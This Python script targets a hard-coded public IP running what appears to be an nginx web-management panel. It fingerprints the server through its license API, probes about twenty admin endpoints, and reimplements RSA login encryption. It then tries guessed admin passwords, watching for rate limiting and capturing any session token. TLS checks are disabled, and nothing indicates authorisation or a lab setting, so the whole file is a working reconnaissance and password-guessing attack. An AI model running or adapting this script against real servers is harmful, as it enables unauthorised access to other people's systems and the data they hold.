import json, re, ssl, time, base64, os, random, urllib.request, urllib.error

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
S = urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))
BASE = "http://38.145.218.130:9000"

def rq(path, method="GET", headers=None, body=None, timeout=25, read=100000):
    h = {"User-Agent": "Mozilla/5.0"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        if isinstance(body, (dict, list)):
            body = json.dumps(body); h.setdefault("Content-Type", "application/json")
        data = body.encode() if isinstance(body, str) else body
    r = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    try:
        resp = S.open(r, timeout=timeout); return resp.status, dict(resp.headers), resp.read(read)
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(read)
    except Exception as e:
        return 0, {}, repr(e).encode()

st, hd, b = rq("/api/licenses")
j = json.loads(b)
print("licenses keys:", list(j.keys()))
for k, v in j.items():
    if not isinstance(v, (list, dict)):
        print("  top", k, "=", str(v)[:100])
def scan(lst, tag):
    for e in lst:
        n = str(e.get("name", ""))
        if "nginx" in n.lower() or "0xjacky" in n.lower() or "jacky" in n.lower():
            print(tag, "HIT", json.dumps(e)[:300])
scan(j.get("backend", []), "be")
scan(j.get("frontend", []), "fe")
print("be count", len(j.get("backend", [])), "fe count", len(j.get("frontend", [])))
st, hd, b = rq("/api/licenses/frontend")
try:
    fe = json.loads(b)
    print("FE:", " | ".join(f"{e.get('name')}={e.get('version')}" for e in fe)[:1500])
except Exception as e:
    print("fe err", e)

print("\n### existence probes")
for m, p in [("POST", "/api/restore"), ("GET", "/api/restore"), ("POST", "/api/llm/models"), ("GET", "/api/config"),
             ("GET", "/api/nodes"), ("GET", "/api/auto_backup"), ("GET", "/api/site_navigation/health_check/1"),
             ("GET", "/api/sites/1/config"), ("GET", "/api/token/short"), ("POST", "/api/token/short"),
             ("GET", "/api/settings/reload"), ("GET", "/api/cluster"), ("GET", "/api/cert_deploy_targets"),
             ("GET", "/api/upstream_discoveries"), ("GET", "/api/blocklist_sources"), ("GET", "/api/nginx_log"),
             ("GET", "/api/self_check"), ("GET", "/api/config_histories"), ("POST", "/api/otp_enroll")]:
    st, hd, b = rq(p, method=m, body={} if m == "POST" else None)
    print(f"{m} {p} -> {st} {b[:90].decode('utf-8','replace').replace(chr(10),' ')}")
    time.sleep(0.05)

def der_parse(data, i=0):
    tag = data[i]; i += 1
    l = data[i]; i += 1
    if l & 0x80:
        nb = l & 0x7f; l = int.from_bytes(data[i:i+nb], "big"); i += nb
    return tag, data[i:i+l], i+l

def parse_rsa_pubkey(pem):
    body = "".join(l for l in pem.strip().splitlines() if not l.startswith("-"))
    der = base64.b64decode(body)
    tag, seq, _ = der_parse(der, 0)
    t1, nb, i = der_parse(seq, 0)
    n = int.from_bytes(nb, "big")
    t2, eb, j2 = der_parse(seq, i)
    e = int.from_bytes(eb, "big")
    return n, e

def rsa_pkcs1v15(pem, msg_bytes):
    n, e = parse_rsa_pubkey(pem)
    k = (n.bit_length() + 7) // 8
    ps_len = k - 3 - len(msg_bytes)
    ps = bytes(random.randint(1, 255) for _ in range(ps_len))
    em = b"\x00\x02" + ps + b"\x00" + msg_bytes
    c = pow(int.from_bytes(em, "big"), e, n)
    return base64.b64encode(c.to_bytes(k, "big")).decode()

st, hd, b = rq("/api/crypto/public_key", "POST", body={"timestamp": int(time.time()), "fingerprint": "probe-fp-h"})
pk = json.loads(b).get("public_key")

def login(u, p):
    body = json.dumps({"encrypted_params": rsa_pkcs1v15(pk, json.dumps({"name": u, "password": p}).encode())})
    st, hd2, b2 = rq("/api/login", "POST", headers={"Content-Type": "application/json"}, body=body)
    print(f"LOGIN {u}/{p} -> {st} {b2[:160].decode('utf-8','replace').replace(chr(10),' ')}")
    return st, b2

print("\n### login attempts (max 10)")
cands = [("zzz_nouser_0101", "x"), ("admin", "Muxla2026!"), ("admin", "Muxla@123"), ("admin", "muxla.la"),
         ("admin", "hotkey@2026"), ("admin", "Hotkey@2026"), ("admin", "1keys@2026"), ("admin", "1keys.ai@2026"),
         ("admin", "HarmonySteep2026"), ("admin", "demo")]
tok = None
for i, (u, p) in enumerate(cands):
    st, b2 = login(u, p)
    if st == 429:
        print("RATE LIMITED at attempt", i + 1); break
    if st == 200:
        tok = json.loads(b2).get("token"); print("TOKEN", str(tok)[:100]); break
    time.sleep(0.4)
print("done")
